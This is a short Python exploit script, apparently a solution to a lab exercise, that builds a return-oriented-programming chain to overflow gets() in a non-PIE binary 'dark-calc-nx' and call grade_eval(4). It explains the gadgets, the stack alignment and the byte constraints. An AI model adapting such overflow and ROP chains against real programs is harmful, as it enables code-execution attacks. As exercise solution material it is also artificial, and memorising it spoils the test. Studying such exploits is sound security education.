#!/usr/bin/env python3
"""Task 3: ROP on dark-calc-nx to call grade_eval(4).

dark-calc-nx has a non-executable stack and an ASLR-randomised stack, but it
is a non-PIE binary, so the code lives at fixed addresses.  We therefore do
not execute anything from the stack; instead we overwrite input()'s return
address and let a chain of `ret`s walk through gadgets in the executable
segment (LOAD R E 0x400000-0x401ca0).

Relevant gadgets (all inside __libc_csu_init, 0x4019d0):

    0x401a33: 5f c3            pop rdi ; ret     (unaligned decode of
                                                   0x401a32's `41 5f`)
    0x401a34: c3               ret
    0x401978:                  grade_eval

Chain (input() frame: expression[16], saved rbp[8], ret addr[8]):

    [24] 0x401a33   pop rdi ; ret      -> rdi = [32] = 4
    [32] 4          grade = 4
    [40] 0x401a34   ret                -> stack-alignment fix
    [48] 0x401978   grade_eval         -> prints "Hope A will be your grade!"

The extra bare `ret` consumes one 8-byte slot so that grade_eval is entered
with rsp % 16 == 8 (the value a normal `call` would leave), keeping the
printf() inside grade_eval 16-byte aligned.  Without it glibc's printf
crashes on a movaps instruction.

No byte in the payload is 0x0a (newline), so gets() reads the whole chain.
"""
import sys

POP_RDI_RET = 0x401A33
RET = 0x401A34
GRADE_EVAL = 0x401978
GRADE = 4

payload = b"A" * 16                                   # expression[16]
payload += b"B" * 8                                   # saved rbp
payload += POP_RDI_RET.to_bytes(8, "little")          # ret -> pop rdi; ret
payload += GRADE.to_bytes(8, "little")                # rdi = 4
payload += RET.to_bytes(8, "little")                  # alignment fix
payload += GRADE_EVAL.to_bytes(8, "little")           # call grade_eval(4)

sys.stdout.buffer.write(payload)
